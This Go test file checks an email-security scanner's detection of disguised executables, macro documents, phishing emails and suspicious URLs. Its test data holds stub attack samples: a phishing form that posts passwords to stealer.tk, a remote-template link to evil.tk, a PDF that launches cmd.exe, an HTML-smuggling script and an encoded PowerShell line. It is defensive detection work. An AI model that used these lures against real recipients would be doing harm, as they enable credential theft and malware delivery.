package common

import (
	"archive/zip"
	"bytes"
	"crypto/rand"
	"encoding/base64"
	"fmt"
	"testing"
	"time"
)

func TestInspectFileHeader_Matrix(t *testing.T) {
	tests := []struct {
		name              string
		filename          string
		contentType       string
		data              []byte
		wantDetected      string
		wantExpected      string
		wantMismatch      bool
		wantDangerMismtch bool
	}{
		{
			name:         "benign PE exe",
			filename:     "app.exe",
			data:         []byte{0x4D, 0x5A, 0x90, 0x00},
			wantDetected: "pe_executable",
			wantExpected: "pe_executable",
		},
		{
			name:         "benign ELF",
			filename:     "tool.elf",
			data:         []byte{0x7F, 'E', 'L', 'F', 0x02, 0x01},
			wantDetected: "elf_executable",
			wantExpected: "elf_executable",
		},
		{
			name:         "benign Mach-O",
			filename:     "macho.bin",
			data:         []byte{0xCF, 0xFA, 0xED, 0xFE, 0x07, 0x00},
			wantDetected: "macho_executable",
			wantExpected: "",
		},
		{
			name:         "benign PDF",
			filename:     "doc.pdf",
			contentType:  "application/pdf",
			data:         []byte("%PDF-1.7\n1 0 obj\n<<>>\nendobj"),
			wantDetected: "pdf",
			wantExpected: "pdf",
		},
		{
			name:         "benign ZIP",
			filename:     "archive.zip",
			data:         []byte{0x50, 0x4B, 0x03, 0x04, 0x14, 0x00},
			wantDetected: "zip_archive",
			wantExpected: "zip_archive",
		},
		{
			name:         "benign OLE2 doc",
			filename:     "report.doc",
			data:         []byte{0xD0, 0xCF, 0x11, 0xE0, 0xA1, 0xB1, 0x1A, 0xE1},
			wantDetected: "ole2_office",
			wantExpected: "ole2_office",
		},
		{
			name:         "benign RAR",
			filename:     "files.rar",
			data:         []byte("Rar!\x1a\x07\x00"),
			wantDetected: "rar_archive",
			wantExpected: "rar_archive",
		},
		{
			name:         "benign 7z",
			filename:     "files.7z",
			data:         []byte{0x37, 0x7A, 0xBC, 0xAF, 0x27, 0x1C, 0x00},
			wantDetected: "7z_archive",
			wantExpected: "7z_archive",
		},
		{
			name:         "benign GZIP",
			filename:     "logs.gz",
			data:         []byte{0x1F, 0x8B, 0x08, 0x00},
			wantDetected: "gzip",
			wantExpected: "gzip",
		},
		{
			name:         "benign LNK",
			filename:     "shortcut.lnk",
			data:         []byte{0x4C, 0x00, 0x00, 0x00, 0x01, 0x14, 0x02, 0x00},
			wantDetected: "windows_lnk",
			wantExpected: "windows_lnk",
		},
		{
			name:         "benign RTF",
			filename:     "note.rtf",
			data:         []byte(`{\rtf1\ansi Hello}`),
			wantDetected: "rtf",
			wantExpected: "rtf",
		},
		{
			name:         "benign PNG",
			filename:     "img.png",
			data:         []byte{0x89, 0x50, 0x4E, 0x47, 0x0D, 0x0A},
			wantDetected: "png",
			wantExpected: "png",
		},
		{
			name:         "benign JPEG",
			filename:     "img.jpg",
			data:         []byte{0xFF, 0xD8, 0xFF, 0xE0},
			wantDetected: "jpeg",
			wantExpected: "jpeg",
		},
		{
			name:         "benign GIF",
			filename:     "anim.gif",
			data:         []byte("GIF89a..."),
			wantDetected: "gif",
			wantExpected: "gif",
		},
		{
			name:         "benign HTML",
			filename:     "page.html",
			data:         []byte("<!DOCTYPE html><html><body>Hi</body></html>"),
			wantDetected: "html",
			wantExpected: "html",
		},
		{
			name:         "benign SVG",
			filename:     "icon.svg",
			data:         []byte(`<svg xmlns="http://www.w3.org/2000/svg"></svg>`),
			wantDetected: "svg",
			wantExpected: "svg",
		},
		{
			name:         "benign bash script",
			filename:     "run.sh",
			data:         []byte("#!/bin/bash\necho ok\n"),
			wantDetected: "script",
			wantExpected: "script",
		},
		{
			name:         "benign plain text",
			filename:     "readme.txt",
			data:         []byte("Normal plain text document.\n"),
			wantDetected: "text",
			wantExpected: "text",
		},
		{
			name:              "PE disguised as PDF",
			filename:          "invoice.pdf",
			contentType:       "application/pdf",
			data:              []byte{0x4D, 0x5A, 0x90, 0x00, 0x03, 0x00},
			wantDetected:      "pe_executable",
			wantExpected:      "pdf",
			wantMismatch:      true,
			wantDangerMismtch: true,
		},
		{
			name:              "ELF disguised as JPG",
			filename:          "photo.jpg",
			data:              []byte{0x7F, 'E', 'L', 'F', 0x02},
			wantDetected:      "elf_executable",
			wantExpected:      "jpeg",
			wantMismatch:      true,
			wantDangerMismtch: true,
		},
		{
			name:              "LNK disguised as DOCX",
			filename:          "contract.docx",
			data:              []byte{0x4C, 0x00, 0x00, 0x00, 0x01, 0x14, 0x02, 0x00},
			wantDetected:      "windows_lnk",
			wantExpected:      "zip_archive",
			wantMismatch:      true,
			wantDangerMismtch: true,
		},
		{
			name:              "HTML disguised as PDF",
			filename:          "statement.pdf",
			data:              []byte("<html><script>alert(1)</script></html>"),
			wantDetected:      "html",
			wantExpected:      "pdf",
			wantMismatch:      true,
			wantDangerMismtch: true,
		},
		{
			name:              "script disguised as PNG",
			filename:          "avatar.png",
			data:              []byte("@echo off\npowershell -enc AAAA"),
			wantDetected:      "script",
			wantExpected:      "png",
			wantMismatch:      true,
			wantDangerMismtch: true,
		},
	}

	for _, tc := range tests {
		t.Run(tc.name, func(t *testing.T) {
			info := InspectFileHeader(tc.filename, tc.contentType, tc.data)
			if info.DetectedType != tc.wantDetected {
				t.Fatalf("DetectedType=%q, want %q", info.DetectedType, tc.wantDetected)
			}
			if info.ExpectedType != tc.wantExpected {
				t.Fatalf("ExpectedType=%q, want %q", info.ExpectedType, tc.wantExpected)
			}
			if info.Mismatch != tc.wantMismatch {
				t.Fatalf("Mismatch=%v, want %v", info.Mismatch, tc.wantMismatch)
			}
			if info.DangerousMismatch != tc.wantDangerMismtch {
				t.Fatalf("DangerousMismatch=%v, want %v", info.DangerousMismatch, tc.wantDangerMismtch)
			}
		})
	}
}

func makeZipBytes(t *testing.T, files map[string][]byte, encrypt bool) []byte {
	t.Helper()
	var buf bytes.Buffer
	zw := zip.NewWriter(&buf)
	for name, content := range files {
		hdr := &zip.FileHeader{
			Name:   name,
			Method: zip.Deflate,
		}
		if encrypt {
			hdr.Flags |= 0x1
		}
		w, err := zw.CreateHeader(hdr)
		if err != nil {
			t.Fatalf("CreateHeader(%s): %v", name, err)
		}
		if _, err := w.Write(content); err != nil {
			t.Fatalf("Write(%s): %v", name, err)
		}
	}
	if err := zw.Close(); err != nil {
		t.Fatalf("zip close: %v", err)
	}
	return buf.Bytes()
}

func TestInspectAttachment_ForensicBattery(t *testing.T) {
	randBytes := make([]byte, 2048)
	_, _ = rand.Read(randBytes)

	peHighEntropy := append([]byte{0x4D, 0x5A, 0x90, 0x00}, randBytes...)
	elfPayload := append([]byte{0x7F, 'E', 'L', 'F', 0x02, 0x01}, randBytes[:512]...)
	obfuscatedJS := []byte(base64.StdEncoding.EncodeToString(randBytes[:1024]))

	encryptedZip := makeZipBytes(t, map[string][]byte{"secret.txt": []byte("locked")}, true)
	ooxmlMacroAndExt := makeZipBytes(t, map[string][]byte{
		"word/vbaProject.bin":          []byte("VBA"),
		"word/_rels/document.xml.rels": []byte(`<Relationship Target="https://evil.tk/tpl.dotm" TargetMode="External"/>`),
	}, false)
	zipWithExe := makeZipBytes(t, map[string][]byte{
		"payload.exe": []byte("MZ\x90\x00dropper"),
	}, false)

	tests := []struct {
		name        string
		filename    string
		contentType string
		data        []byte
		check       func(t *testing.T, f AttachmentFinding)
	}{
		{
			name:        "benign PDF",
			filename:    "manual.pdf",
			contentType: "application/pdf",
			data:        []byte("%PDF-1.7\n1 0 obj\n<< /Type /Catalog >>\nendobj\n"),
			check: func(t *testing.T, f AttachmentFinding) {
				if f.RiskScore >= 40 || f.HeaderMismatch {
					t.Fatalf("benign PDF flagged: %+v", f)
				}
			},
		},
		{
			name:        "benign PNG and TXT",
			filename:    "notes.txt",
			contentType: "text/plain",
			data:        []byte("Meeting notes for Monday morning."),
			check: func(t *testing.T, f AttachmentFinding) {
				if f.RiskScore != 0 {
					t.Fatalf("expected RiskScore=0, got %d (%+v)", f.RiskScore, f)
				}
			},
		},
		{
			name:        "PE disguised as PDF with high entropy",
			filename:    "factura.pdf",
			contentType: "application/pdf",
			data:        peHighEntropy,
			check: func(t *testing.T, f AttachmentFinding) {
				if !f.DangerousMismatch || f.Entropy < 7.0 || f.RiskScore < 85 {
					t.Fatalf("expected high-risk PE-as-PDF, got %+v", f)
				}
			},
		},
		{
			name:        "ELF disguised as JPG",
			filename:    "foto.jpg",
			contentType: "image/jpeg",
			data:        elfPayload,
			check: func(t *testing.T, f AttachmentFinding) {
				if !f.DangerousMismatch || f.RiskScore < 75 {
					t.Fatalf("expected high-risk ELF-as-JPG, got %+v", f)
				}
			},
		},
		{
			name:     "double extension pdf.exe",
			filename: "factura.pdf.exe",
			data:     []byte("MZ\x90\x00"),
			check: func(t *testing.T, f AttachmentFinding) {
				if !f.DoubleExtension || f.RiskScore < 70 {
					t.Fatalf("expected DoubleExtension high risk, got %+v", f)
				}
			},
		},
		{
			name:     "double extension docx.js",
			filename: "contrato.docx.js",
			data:     []byte("var x = 1;"),
			check: func(t *testing.T, f AttachmentFinding) {
				if !f.DoubleExtension || f.RiskScore < 70 {
					t.Fatalf("expected DoubleExtension high risk, got %+v", f)
				}
			},
		},
		{
			name:     "Unicode RTL override",
			filename: "doc\u202efdp.exe",
			data:     []byte("MZ\x90\x00"),
			check: func(t *testing.T, f AttachmentFinding) {
				if !f.RTLOverride || f.RiskScore < 70 {
					t.Fatalf("expected RTLOverride high risk, got %+v", f)
				}
			},
		},
		{
			name:     "obfuscated high-entropy JS",
			filename: "loader.js",
			data:     obfuscatedJS,
			check: func(t *testing.T, f AttachmentFinding) {
				if f.Entropy < 5.8 || f.RiskScore < 70 {
					t.Fatalf("expected obfuscated JS high risk, got %+v", f)
				}
			},
		},
		{
			name:     "PDF with Launch and JavaScript",
			filename: "form.pdf",
			data:     []byte("%PDF-1.7\n<< /OpenAction << /S /JavaScript /JS (x) /Launch (cmd.exe) >> >>"),
			check: func(t *testing.T, f AttachmentFinding) {
				if !f.HasSuspiciousPDF || f.RiskScore < 55 {
					t.Fatalf("expected HasSuspiciousPDF, got %+v", f)
				}
			},
		},
		{
			name:     "OLE2 with VBA macro and Equation.3",
			filename: "invoice.doc",
			data:     append([]byte{0xD0, 0xCF, 0x11, 0xE0, 0xA1, 0xB1, 0x1A, 0xE1}, []byte("vbaProject AutoOpen Equation.3")...),
			check: func(t *testing.T, f AttachmentFinding) {
				if !f.HasMacros || f.RiskScore < 95 {
					t.Fatalf("expected HasMacros and score>=95, got %+v", f)
				}
			},
		},
		{
			name:     "RTF with objdata exploit marker",
			filename: "memo.rtf",
			data:     []byte(`{\rtf1{\object\objocx{\*\objdata 01050000}}}`),
			check: func(t *testing.T, f AttachmentFinding) {
				if f.RiskScore < 50 {
					t.Fatalf("expected score>=50 for RTF objdata, got %+v", f)
				}
			},
		},
		{
			name:     "encrypted ZIP archive",
			filename: "docs.zip",
			data:     encryptedZip,
			check: func(t *testing.T, f AttachmentFinding) {
				if !f.EncryptedArchive || f.RiskScore < 40 {
					t.Fatalf("expected EncryptedArchive=true, got %+v", f)
				}
			},
		},
		{
			name:     "OOXML with vbaProject.bin and External TargetMode",
			filename: "order.docx",
			data:     ooxmlMacroAndExt,
			check: func(t *testing.T, f AttachmentFinding) {
				if !f.HasMacros || f.RiskScore < 95 {
					t.Fatalf("expected HasMacros and score>=95, got %+v", f)
				}
			},
		},
		{
			name:     "ZIP containing inner executable",
			filename: "bundle.zip",
			data:     zipWithExe,
			check: func(t *testing.T, f AttachmentFinding) {
				if len(f.InnerDangerousFiles) != 1 || f.InnerDangerousFiles[0] != "payload.exe" {
					t.Fatalf("expected inner payload.exe, got %+v", f)
				}
				if len(f.InnerHashes) != 1 || len(f.InnerHashes[0]) != 64 {
					t.Fatalf("expected 64-hex inner hash, got %+v", f.InnerHashes)
				}
				if f.RiskScore < 65 {
					t.Fatalf("expected score>=65, got %d", f.RiskScore)
				}
			},
		},
		{
			name:     "HTML smuggling attachment",
			filename: "view.html",
			data:     []byte(`<html><script>var b=atob("TVqQ");var u=new Uint8Array(b.length);var bl=new Blob([u]);URL.createObjectURL(bl);</script></html>`),
			check: func(t *testing.T, f AttachmentFinding) {
				if !f.HTMLSmuggling || f.RiskScore < 55 {
					t.Fatalf("expected HTMLSmuggling=true, got %+v", f)
				}
			},
		},
	}

	for _, tc := range tests {
		t.Run(tc.name, func(t *testing.T) {
			f := InspectAttachment(tc.filename, tc.contentType, tc.data)
			if len(f.SHA256) != 64 || len(f.SHA1) != 40 || len(f.MD5) != 32 {
				t.Fatalf("expected full SHA256/SHA1/MD5 hashes, got %+v", f)
			}
			tc.check(t, f)
		})
	}
}

func TestAnalyzeRawEmail_Scenarios(t *testing.T) {
	t.Run("clean multipart email", func(t *testing.T) {
		pdfB64 := base64.StdEncoding.EncodeToString([]byte("%PDF-1.7\n1 0 obj\n<<>>\nendobj\n"))
		raw := fmt.Sprintf("From: \"Alice\" <alice@corp.example>\r\n"+
			"To: bob@corp.example\r\n"+
			"Subject: Quarterly report\r\n"+
			"Authentication-Results: mx.corp.example; spf=pass; dkim=pass; dmarc=pass\r\n"+
			"MIME-Version: 1.0\r\n"+
			"Content-Type: multipart/mixed; boundary=\"CLEAN1\"\r\n\r\n"+
			"--CLEAN1\r\nContent-Type: text/plain\r\n\r\nPlease review https://intranet.corp.example/q3.\r\n"+
			"--CLEAN1\r\nContent-Type: application/pdf; name=\"q3.pdf\"\r\nContent-Transfer-Encoding: base64\r\n\r\n%s\r\n--CLEAN1--\r\n", pdfB64)

		res := AnalyzeRawEmail([]byte(raw), "clean.eml")
		if res.Verdict != "allow" || res.RiskScore >= 40 {
			t.Fatalf("expected allow, got verdict=%s score=%d reasons=%v", res.Verdict, res.RiskScore, res.Reasons)
		}
	})

	t.Run("BEC display-name spoofing + Reply-To + Return-Path mismatch", func(t *testing.T) {
		raw := "From: \"ceo@corp.example\" <scammer@evil.xyz>\r\n" +
			"Reply-To: payments@offshore.top\r\n" +
			"Return-Path: <bounce@other-evil.ml>\r\n" +
			"Subject: Urgent wire transfer\r\n\r\n" +
			"Please send the wire transfer today.\r\n"

		res := AnalyzeRawEmail([]byte(raw), "bec.eml")
		if res.Verdict != "block" || len(res.SpoofingIndicators) < 3 {
			t.Fatalf("expected block with >=3 spoofing indicators, got verdict=%s spoof=%v", res.Verdict, res.SpoofingIndicators)
		}
	})

	t.Run("HTML anchor mismatch and embedded password form", func(t *testing.T) {
		raw := "From: notify@bank.example\r\n" +
			"Subject: Verify your account\r\n" +
			"Content-Type: text/html; charset=utf-8\r\n\r\n" +
			`<html><body><a href="https://stealer.tk/auth">https://bank.example/login</a>` +
			`<form action="https://stealer.tk/post"><input type="password" name="pw"></form></body></html>`

		res := AnalyzeRawEmail([]byte(raw), "phish_html.eml")
		if res.Verdict != "block" || len(res.PhishingIndicators) < 2 {
			t.Fatalf("expected block with >=2 phishing indicators, got verdict=%s phish=%v", res.Verdict, res.PhishingIndicators)
		}
	})

	t.Run("nested multipart alternative with quoted-printable and standalone wrapper", func(t *testing.T) {
		raw := "From: sender@evil.tk\r\n" +
			"Subject: Nested\r\n" +
			"MIME-Version: 1.0\r\n" +
			"Content-Type: multipart/mixed; boundary=\"OUT\"\r\n\r\n" +
			"--OUT\r\nContent-Type: multipart/alternative; boundary=\"IN\"\r\n\r\n" +
			"--IN\r\nContent-Type: text/html\r\nContent-Transfer-Encoding: quoted-printable\r\n\r\n" +
			`<a href=3D"https://evil-qp.tk/auth">https://corp.com/login</a>` + "\r\n" +
			"--IN--\r\n--OUT--\r\n"

		res := AnalyzeRawEmail([]byte(raw), "nested.eml")
		if len(res.ExtractedURLs) < 1 || res.RiskScore < 45 {
			t.Fatalf("expected extracted URLs and score>=45, got urls=%v score=%d", res.ExtractedURLs, res.RiskScore)
		}

		standalone := AnalyzeStandaloneAttachment("C:\\Temp\\Outlook\\doc.pdf.exe", []byte("MZ\x90\x00"))
		if standalone.Verdict != "block" || len(standalone.Attachments) != 1 {
			t.Fatalf("expected standalone block, got %+v", standalone)
		}
	})
}

func TestURLHeuristicsAndExtraction_Matrix(t *testing.T) {
	tests := []struct {
		name     string
		url      string
		minScore int
		maxScore int
	}{
		{"credentials in URL", "https://admin:secret@login.example.com/auth", 40, 100},
		{"punycode homograph", "https://xn--pple-43d.com/signin", 25, 100},
		{"raw IP exe download", "http://203.0.113.55/drop/agent.exe", 50, 100},
		{"double extension URL", "https://files.example.org/invoice.pdf.exe", 55, 100},
		{"brand impersonation deep subdomain", "https://paypal.verify.account.evil.tk/signin", 70, 100},
		{"safe microsoft docs", "https://docs.microsoft.com/en-us/windows/security", 0, 0},
		{"safe github repo", "https://github.com/google/go-github", 0, 0},
	}

	for _, tc := range tests {
		t.Run(tc.name, func(t *testing.T) {
			score, _ := EvaluateURLHeuristics(tc.url)
			if score < tc.minScore || score > tc.maxScore {
				t.Fatalf("EvaluateURLHeuristics(%q)=%d, want [%d, %d]", tc.url, score, tc.minScore, tc.maxScore)
			}
		})
	}

	// Shared hosting matrix
	for _, d := range []string{"drive.google.com", "github.com", "dropbox.com", "cdn.discordapp.com", "s3.amazonaws.com", "bit.ly"} {
		if !IsSharedHostingDomain(d) {
			t.Fatalf("expected %s to be shared hosting", d)
		}
	}
	for _, d := range []string{"evil-c2.example", "corp.local", "phishing.tk"} {
		if IsSharedHostingDomain(d) {
			t.Fatalf("expected %s NOT to be shared hosting", d)
		}
	}

	// Payload round-trip & negative decode
	uEnc, err := EncodeURLPayload(URLTelemetryPayload{URL: "https://evil.example", Domain: "evil.example", Timestamp: time.Now().Unix()})
	if err != nil {
		t.Fatal(err)
	}
	if uDec, ok := DecodeURLPayload(uEnc); !ok || uDec.Domain != "evil.example" {
		t.Fatalf("DecodeURLPayload failed: ok=%v dec=%+v", ok, uDec)
	}
	if _, ok := DecodeURLPayload("wrong:{}"); ok {
		t.Fatal("expected false for wrong prefix")
	}
	if _, ok := DecodeURLPayload(URLEventPrefix + "{invalid"); ok {
		t.Fatal("expected false for invalid JSON")
	}
	if _, ok := DecodeEmailPayload(EmailEventPrefix + "{invalid"); ok {
		t.Fatal("expected false for invalid email JSON")
	}
}
